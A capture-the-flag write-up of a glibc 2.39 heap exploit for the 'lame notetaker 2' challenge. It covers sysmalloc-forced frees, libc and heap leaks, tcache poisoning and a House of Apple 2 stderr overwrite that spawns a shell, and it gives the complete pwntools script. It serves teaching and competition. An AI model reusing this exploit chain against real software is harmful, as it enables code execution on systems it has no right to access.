---
title: lame notetaker 2
date: 2026-11-28
category: pwn
event: IBOH CTF 2025
standfirst: >-
  A note manager with no delete and no free. One overflowed header word turns
  glibc's own sysmalloc failure path into the free the exploit needs.
summary: IBOH CTF 2025 · sysmalloc free, tcache poison, House of Apple 2
flags: 1 of 1
solver: w6rst
files:
  - notetaker
  - libc.so.6
  - ld-linux-x86-64.so.2
  - Dockerfile
checksec:
  relro: Full
  canary: true
  nx: true
  pie: true
  rpath: none
  runpath: none
  fortify: false
---

Create, read, edit. No delete, no `free`, no format string, no stack buffer. The
only bug is that both writers ask `read` for `size + 0x10` bytes, so every note
overruns into the next chunk's header by exactly one qword of `size` and one
qword of data.

That is a small primitive, but it is aimed at the one field that matters: if the
next chunk is the top, I can lie about how much heap is left, and glibc will do
the freeing for me when the lie fails an allocation.

Every memory protection is on, and none of them is in the way: the corruption is
on the heap, there is no code address to hard-code, and the payload never runs as
code. All I need is one free, one libc leak and one heap leak.

## The bug

Both `create_note` and `edit_note` end with the same two instructions:

```asm title="create_note / edit_note — the read length"
mov  eax, [rbp-0xc]     ; sizes[idx], the *requested* size
add  eax, 0x10          ; + 0x10
movsxd rdx, eax
mov  rsi, [rbp-0x8]     ; notes[idx]
mov  edi, 0x0
call read
```

Rebuilt, that is:

```c title="notetaker.c, reconstructed"
void create_note(void) {
    int idx = get_int();
    if (idx < 0 || idx > 19) return;
    int size = get_int();
    char *buf = malloc(size);
    if (!buf) return;
    notes[idx] = buf;
    sizes[idx] = size;
    read(0, buf, size + 0x10);   // size, plus room for a terminator
}
```

The `+ 0x10` is not a bounds error in the usual "one byte past the end" sense.
`read` takes a *count*, so it writes up to `size + 0x10` bytes, and `sizes[idx]`
stores the requested size rather than `malloc_usable_size()`. For the sizes this
exploit uses, the extra bytes land on the next chunk's `size` field and then on
the first qword of its data.

## Where the overflow lands

`request2size` rounds up to `(req + 8 + 15) & ~15`, so the chunk is `size + 8`
and the usable area is exactly `size` for aligned requests:

<div class="table-wrap">
<table class="data">
  <caption>payload offsets per request</caption>
  <thead>
    <tr><th>request</th><th>chunk</th><th>next `size` field</th></tr>
  </thead>
  <tbody>
    <tr><td>`0x18`</td><td>`0x20`</td><td>`user + 0x18`</td></tr>
    <tr><td>`0x1ce8`</td><td>`0x1cf0`</td><td>`user + 0x1ce8`</td></tr>
    <tr><td>`0x1cf8`</td><td>`0x1d00`</td><td>`user + 0x1cf8`</td></tr>
    <tr><td>`0x2d8`</td><td>`0x2e0`</td><td>`user + 0x2d8`</td></tr>
  </tbody>
</table>
</div>

So the payload shape is always `b'X' * size + p64(new_size)`: the fill ends on
the neighbour's `prev_size`, the appended qword lands on its `size`. Sending
eight more bytes reaches the neighbour's first user qword, which is how the
tcache `next` pointer gets planted later.

Corrupting an in-use chunk's size does nothing useful, because the program never
frees. Corrupting the **top** chunk's size does: `malloc` consults it on every
allocation.

## Making a free out of an allocation failure

If a request does not fit in the top chunk, `_int_malloc` gives up and calls
`sysmalloc`, which extends the brk and frees the leftovers of the old top — after
trimming `MINSIZE` (0x20) and calling `_int_free`. That is a real free, and the
program does not have to provide one.

I never defeat glibc's top-size check; I make it fail. Two numbers follow from
that:

| forged size | after `- 0x20` | lands in |
|---|---|---|
| `0xd50` (`0xd51`) | `0xd30` | unsorted bin → largebin (libc leak) |
| `0x300` (`0x301`) | `0x2e0` | `tcache[0x2c]` (poisonable) |

The low bit in `0xd51`/`0x301` is `PREV_INUSE`; clearing it trips an assert.

<div class="note">
  <b>THE 0x20</b>
  Every constant in the script is `0x20` larger than the size I actually want in the bin, because `sysmalloc` trims one `MINSIZE` before freeing.
</div>

## Forging the top chunk

```python title="xploit.py — first forge"
create(0, 0x18, b'chunk0')
edit(0, b'A'*0x18 + p64(0xd51))
```

`create(0)` gives the first chunk. Its neighbour is the top, whose header sits at
`heap_base + 0x2b0`; `edit(0, …)` writes `0x18` bytes of fill (the last eight
become the top's `prev_size`, which is never read) and then `0xd51` over the top's
`size`. The heap now claims to end 0xd50 bytes after that header.

```python title="xploit.py — force the free"
create(1, 0x1000, b'chunk1')
```

A `0x1010` request cannot be served from a 0xd50 top, so `sysmalloc` extends the
brk and frees the old top as a `0xd30` chunk in the unsorted bin, with
`fd = bk = main_arena + 0x60`. The new note itself comes from the fresh region
higher up.

## Leaking libc

The freed top is sitting in the unsorted bin. `create(1, 0x1ce8)` reuses index 1
(the program only validates the index range, not whether it is occupied), and
because the request is larger than the unsorted chunk, glibc sorts it into a
largebin on the way through. Sorting writes bin pointers into the chunk.

`create(2, 0x500)` then splits that chunk and returns the front of it — with the
bin pointers still in its user data:

```python title="xploit.py — libc leak"
edit(2, b'B'*8)
read_note(2)
leak = u64(io.recvline().strip()[-6:].ljust(8, b'\x00'))
libc.address = leak - 0x204120
```

The stale `bk` is `main_arena + 0x660` = `libc + 0x204120`, which is the largebin
head for this size. `read_note` uses `puts`, so it prints the eight `B`s I wrote
and then keeps going into the pointer until the first NUL — six useful bytes,
because the top two bytes of a user-space address are zero.

<div class="note">
  <b>WHY THE 8 B'S</b>
  They are not padding: `puts` needs a marker so the parse knows where the pointer starts. The overwrite also proves I control the chunk's first qword, which matters when I poison the bin.
</div>

`leak & 0xfff == 0x120` is not a sufficient sanity check. If one of the low six
bytes is NUL the line comes back short and the slice is filler; check the length
instead (8 + 6 bytes).

## Leaking the heap

Safe-linking needs the heap base, and the same chunk still holds its own header
in `fd_nextsize` (a largebin chunk that is the only one of its size points at
itself). Printing one qword further:

```python title="xploit.py — heap leak"
edit(2, b'B'*0x10)
read_note(2)
heap_leak = u64(io.recvline().strip()[-6:].ljust(8, b'\x00'))
heap_base = heap_leak - 0x2b0
```

This chunk was carved from the original top, whose header is at `heap_base +
0x2b0`. Both leaks come out of one chunk in one connection, which is why the
exploit never needs a restart.

## Two more forged tops, into tcache

The first free was large, which is what produced the leak. Now I want a chunk
small enough for tcache, because tcache is the one bin I can poison without
another free.

```python title="xploit.py — forge and free twice"
edit(1, b'C'*0x1ce8 + p64(0x301))   # top after the 0x1ce8 note -> 0x300
create(3, 0x1cf8, b'chunk3')        # too big -> free -> tcache[0x2c], +0x23d10
edit(3, b'D'*0x1cf8 + p64(0x301))   # next top -> 0x300
create(4, 0x2000, b'chunk4')        # free -> second entry, +0x44d10
```

Each round frees a different forged top, so tcache's double-free check
(`e->key == tcache`) never fires even though the bin receives the same size
twice.

```text title="heap layout"
heap_base + 0x290   note 0 chunk
heap_base + 0x2b0   first top (freed by the first forge)
heap_base + 0x23d00 second top -> tcache[0x2c], entry +0x23d10
heap_base + 0x44d00 third top  -> tcache[0x2c], entry +0x44d10
```

tcache index for `0x2e0` is `(0x2e0 - 0x20) / 0x10 = 0x2c`, and the chain is
LIFO: `0x44d10 -> 0x23d10 -> 0`. `0x2e0` is under `tcache_max` (0x410), which is
the entire reason the forged size is `0x300`.

## Walking through safe-linking

glibc 2.39 stores the tcache `next` as `(chunk_addr >> 12) ^ target`, where
`chunk_addr` is the address of the `next` field — the user pointer of the freed
chunk. The heap leak gave me the base, so the mask is known and any target is
reachable.

```python title="xploit.py — poison"
mangle_target = mangle(heap_base+0x44d00+0x10, libc.sym['_IO_2_1_stderr_'])
edit(3, b'C'*0x1cf8 + p64(0x2e1) + p64(mangle_target))
```

`edit(3, …)` starts at the `0x1cf8` note. After `0x1cf8` bytes it lands on the
forged top's `size` at `+0x44d08`; the next qword is the tcache `next` field at
`+0x44d10`, which is exactly the entry the script mangles. The `0x2e1` keeps the
header self-consistent (the free already happened, so it is cosmetic).

`mangle(heap_base, ptr)` is misnamed in my boilerplate: the first argument is the
address of the `next` field, not the base. The call site passes `+0x44d00+0x10`,
which is that address.

## `malloc` returns `stderr`

```python title="xploit.py — pop the poisoned entry"
create(5, 0x2d8, b'chunk5')   # pops heap+0x44d10
create(6, 0x2d8, b'chunk6')   # pops _IO_2_1_stderr_
```

`0x2d8` is not magic: it is the largest request that still rounds to `0x2e0`, so
both allocations come from the bin I poisoned. The program stores `stderr` in
`notes[6]` and believes it is a note of `0x2d8` bytes, so `edit(6, …)` will write
`0x2e8` bytes over the live `_IO_FILE_plus`.

## House of Apple 2

There are no hooks left in 2.39 and vtables are validated, so the only
attacker-reachable indirect calls are in stdio. House of Apple 2 uses a real
vtable for the first call and an attacker-controlled wide vtable for the second.

<div class="table-wrap">
<table class="data">
  <caption>the forged _IO_FILE_plus</caption>
  <thead>
    <tr><th>offset</th><th>field</th><th>value</th><th>why</th></tr>
  </thead>
  <tbody>
    <tr><td>`+0x00`</td><td>`_flags`</td><td>`"  sh\0\0\0\0"`</td><td>becomes the command string</td></tr>
    <tr><td>`+0x20`</td><td>`_IO_write_base`</td><td>`0`</td><td>`write_ptr > write_base` = pending output</td></tr>
    <tr><td>`+0x28`</td><td>`_IO_write_ptr`</td><td>`1`</td><td>ditto</td></tr>
    <tr><td>`+0x68`</td><td>`_chain`</td><td>`&system`</td><td>aliases the function pointer</td></tr>
    <tr><td>`+0x88`</td><td>`_lock`</td><td>`stderr - 0x10`</td><td>writable, unused on this path</td></tr>
    <tr><td>`+0x98`</td><td>`_codecvt`</td><td>`stderr`</td><td>makes `_wide_vtable` read as `stderr`</td></tr>
    <tr><td>`+0xa0`</td><td>`_wide_data`</td><td>`stderr - 0x48`</td><td>zeroed libc data for the backup area</td></tr>
    <tr><td>`+0xc0`</td><td>`_mode`</td><td>`0`</td><td>selects the non-wide flush branch</td></tr>
    <tr><td>`+0xd8`</td><td>`vtable`</td><td>`&_IO_wfile_jumps`</td><td>a real vtable, so the check passes</td></tr>
  </tbody>
</table>
</div>

```python title="xploit.py — build the FILE"
file = IO_FILE_plus_struct().house_of_apple2_execmd_when_exit(
    libc.sym['_IO_2_1_stderr_'], libc.sym['_IO_wfile_jumps'], libc.sym.system, "sh")
```

Two aliases do the work, and they are worth spelling out:

* `_wide_data = stderr - 0x48` points at libc data where the wide
  `_IO_write_base` (`+0x18`) and `_IO_buf_base` (`+0x30`) are zero, so
  `_IO_wfile_overflow` takes the "no buffer yet" branch into `_IO_wdoallocbuf`.
* `_codecvt = stderr` and `_chain = &system` mean the qword at
  `_wide_data + 0xe0` (the wide vtable) reads back as `stderr`, and
  `[stderr + 0x68]` reads back as `system`. The indirect call inside
  `_IO_wdoallocbuf` is therefore `[stderr + 0x68](stderr)` — and `stderr` starts
  with the bytes `"  sh"`. The file object is both the vtable and the command.

`edit(6, file)` writes `0xe0` bytes over `stderr`.

## Exit does the rest

No stack pivot, no second bug. The program exits normally and glibc flushes:

```text title="trigger chain"
exit
 └─ __run_exit_handlers
     └─ _IO_cleanup
         └─ _IO_flush_all
             └─ _IO_OVERFLOW(stderr, EOF)        = [vtable+0x18] = _IO_wfile_overflow
                 └─ _IO_wdoallocbuf(stderr)
                     └─ [stderr+0x68](stderr)    = system("  sh")
```

With `_mode = 0`, `_IO_write_base = 0` and `_IO_write_ptr = 1`, `_IO_flush_all`
sees pending output on a non-wide file and calls the overflow slot.
`_IO_wfile_jumps` is a genuine entry in `__io_vtables`, so the vtable check is
satisfied — and the call that actually grants control is the second one, taken
from `_wide_data->_wide_vtable`, which is just file data.

After the shell exits there is a `free(): invalid pointer`. `system` returns a
value that is not `-1`, so `_IO_wfile_overflow` continues into
`_IO_free_wbackup_area`, which frees the "save base" of a `_wide_data` that is
libc data rather than a heap pointer. Harmless: everything the shell was asked to
do has already run.

## Exploit

The full script, same as `xploit.py`. `GDB=1` opens it under pwndbg,
`REMOTE=1 ./xploit.py <host> <port>` points it at the service.

```python title="xploit.py"
from pwn import *
from pwncli import IO_FILE_plus_struct


def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './notetaker_patched'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'info'

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logbase(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)
def mangle(heap_base, ptr):return (heap_base >> 12) ^ ptr
def demangle(mangled_ptr, heap_base):return (heap_base >> 12) ^ mangled_ptr

# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# Lib-C library
libc = ELF("./libc/libc.so.6")
ld = ELF("./libc/ld-linux-x86-64.so.2")

# Helper functions
def create(idx, size, data):
    sla(b'>> ', b'1')
    sla(b'>> ', str(idx).encode())
    sla(b'>> ', str(size).encode())
    sa(b'>> ', data)

def read_note(idx):
    sla(b'>> ', b'2')
    sla(b'>> ', str(idx).encode())

def edit(idx, data):
    sla(b'>> ', b'3')
    sla(b'>> ', str(idx).encode())
    sa(b'>> ', data)

io = start()

create(0,0x18,b'chunk0')
edit(0,b'A'*0x18 + p64(0xd51))
create(1,0x1000,b'chunk1')
create(1,0x1ce8,b'chunk1sec')
create(2,0x500,b'chunk2')

edit(2,b'B'*8)
read_note(2)
leak = u64(io.recvline().strip()[-6:].ljust(8,b'\x00'))
libc.address = leak - 0x204120
logleak('leak',leak)
loglibc()
#
edit(2,b'B'*0x10)
read_note(2)
heap_leak = u64(io.recvline().strip()[-6:].ljust(8,b'\x00')) 
heap_base = heap_leak - 0x2b0
logleak('heap leak',heap_leak)
logleak('heap base',heap_base)
#
edit(1,b'C'*0x1ce8 + p64(0x301))
create(3,0x1cf8,b'chunk3')
edit(3,b'D'*0x1cf8 + p64(0x301))
create(4,0x2000,b'chunk4')
#
file = IO_FILE_plus_struct().house_of_apple2_execmd_when_exit(libc.sym['_IO_2_1_stderr_'], libc.sym._IO_wfile_jumps, libc.sym.system, "sh")
print(file)
#
mangle_target = mangle(heap_base+0x44d00+0x10,libc.sym['_IO_2_1_stderr_'])
edit(3,b'C'*0x1cf8 + p64(0x2e1) + p64(mangle_target))
create(5,0x2d8,b'chunk5')
create(6,0x2d8,b'chunk6')
edit(6,file)
sl(b'4')


io.interactive()
```

It targets `./notetaker_patched`, which is not a fixed build: the code sections
and Build ID are byte-identical to `notetaker`. It only swaps `PT_INTERP` and
adds a RUNPATH so the binary loads the provided `libc.so.6`
(`2.39-0ubuntu8.6`) instead of the host's `2.39-0ubuntu8.12`. Every offset in the
script — `0x204120`, `0x2044e0`, `0x202228`, `0x58750` — is a symbol offset in
that libc, so the patched copy is what makes a local run match the remote.

Two leftovers: `offset = 72` is unused boilerplate, and `ld` is only loaded
because I needed it while checking the runtime.

## What I took away

* **A too-small top size is a free primitive.** I did not defeat the top-size
  check, I made it fail, so `sysmalloc` trimmed and freed the old top. With no
  delete in the program, that was the only way into a bin.
* **Read the trim.** `MINSIZE` is why the freed sizes are `0xd30` and `0x2e0`,
  and why every constant is `0x20` larger than the size I want in the bin.
* **One split largebin chunk leaks twice.** `bk` gives libc, `fd_nextsize` gives
  the heap, in the same session.
* **Safe-linking is a key, not a wall.** The mask is the address of the pointer
  being protected, so the heap leak is all it takes.
* **The second indirect call is the interesting one.** `_IO_wfile_jumps` passes
  the vtable check; the call that runs comes from `_wide_data->_wide_vtable`,
  which is file data I control.
* **Check the length of every leaked line.** `puts` stops at the first NUL, and
  a short line still looks plausible if you only check the low bits.
